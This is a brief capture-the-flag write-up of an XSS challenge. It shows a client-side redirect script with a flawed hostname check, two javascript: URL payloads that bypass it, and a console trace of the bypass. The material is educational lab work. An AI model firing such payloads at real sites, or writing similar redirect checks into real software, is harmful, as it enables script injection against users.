# Simple XSS challenge by Penultimate - #0

## Challenge

https://penultimate.github.io/challenges/XSS/000000-xss

![image](https://user-images.githubusercontent.com/18099289/36552634-3972b758-17f2-11e8-8771-41b83cc5ffcc.png)

```js
var site = "https://penultimate.github.io";
var redirect = document.location + '';
redirect = redirect.split("redirect=")[1];
redirect = decodeURIComponent(redirect);
if (redirect.indexOf(site) > -1 && redirect.split("://")[1].split("/")[0] === site.split("://")[1].split("/")[0]) {
    location.href = redirect;
}
```

## Solutions

The solution requires `https://penultimate.github.io` to be located in the payload since 

```
https://penultimate.github.io/challenges/XSS/000000-xss?redirect=javascript:alert`https://penultimate.github.io/`

https://penultimate.github.io/challenges/XSS/000000-xss?redirect=javascript:alert(1)//https://penultimate.github.io
```

```js
> site = "https://penultimate.github.io";
"https://penultimate.github.io"
> redirect = document.location + '';
"https://penultimate.github.io/challenges/XSS/000000-xss?redirect=javascript:alert`https://penultimate.github.io/`"
> redirect = redirect.split("redirect=")[1];
"javascript:alert`https://penultimate.github.io/`"
> redirect = decodeURIComponent(redirect);
"javascript:alert`https://penultimate.github.io/`"
> redirect.indexOf(site) > -1 && redirect.split("://")[1].split("/")[0]
"penultimate.github.io"
> site.split("://")[1].split("/")[0]
"penultimate.github.io"
> location.href = redirect;
"javascript:alert`https://penultimate.github.io/`"
```